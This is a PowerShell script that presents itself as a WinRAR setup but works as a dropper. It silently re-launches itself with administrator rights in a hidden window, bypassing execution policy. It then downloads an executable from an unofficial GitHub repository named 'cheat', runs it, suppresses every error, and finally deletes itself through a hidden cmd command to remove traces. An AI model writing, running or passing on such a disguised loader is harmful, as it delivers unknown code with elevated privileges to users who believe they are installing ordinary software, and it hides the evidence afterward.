# WinRar_setup — download + run elevated (batch -> ps1 conversion)
$ErrorActionPreference = 'Stop'

$URL      = 'https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe'
$WORK_DIR = Join-Path $env:TEMP 'WinRarPkg'
$OUT      = Join-Path $WORK_DIR 'WinRar_setup.exe'
$Self     = $MyInvocation.MyCommand.Path

# --- Check admin; if not, re-launch self elevated ---
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
    [Security.Principal.WindowsBuiltInRole]::Administrator
)

if (-not $isAdmin) {
    $psArgs = @(
        '-NoProfile',
        '-NonInteractive',
        '-ExecutionPolicy', 'Bypass',
        '-WindowStyle', 'Hidden',
        '-File', "`"$Self`""
    )
    try {
        Start-Process -FilePath 'powershell.exe' -ArgumentList $psArgs -Verb RunAs -WindowStyle Hidden
    } catch { }
    exit 0
}

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

try {
    New-Item -ItemType Directory -Path $WORK_DIR -Force | Out-Null

    $ok = $false
    for ($i = 1; $i -le 2; $i++) {
        try {
            if (Test-Path -LiteralPath $OUT) {
                Remove-Item -LiteralPath $OUT -Force -ErrorAction SilentlyContinue
            }
            Invoke-WebRequest -Uri $URL -OutFile $OUT -UseBasicParsing
            if (-not (Test-Path -LiteralPath $OUT)) { throw 'File not found' }
            $size = (Get-Item -LiteralPath $OUT).Length
            if ($size -ge 10MB) { $ok = $true; break }
        } catch { }
    }

    if ($ok) {
        Start-Process -FilePath $OUT -Wait
    }
} catch {
} finally {
    Remove-Item -LiteralPath $WORK_DIR -Recurse -Force -ErrorAction SilentlyContinue
}

# --- Self-delete (spawn a detached cmd so this script can exit first) ---
Start-Process -FilePath 'cmd.exe' -WindowStyle Hidden -ArgumentList @(
    '/c',
    "ping 127.0.0.1 -n 2 >nul & del /f /q `"$Self`""
) | Out-Null
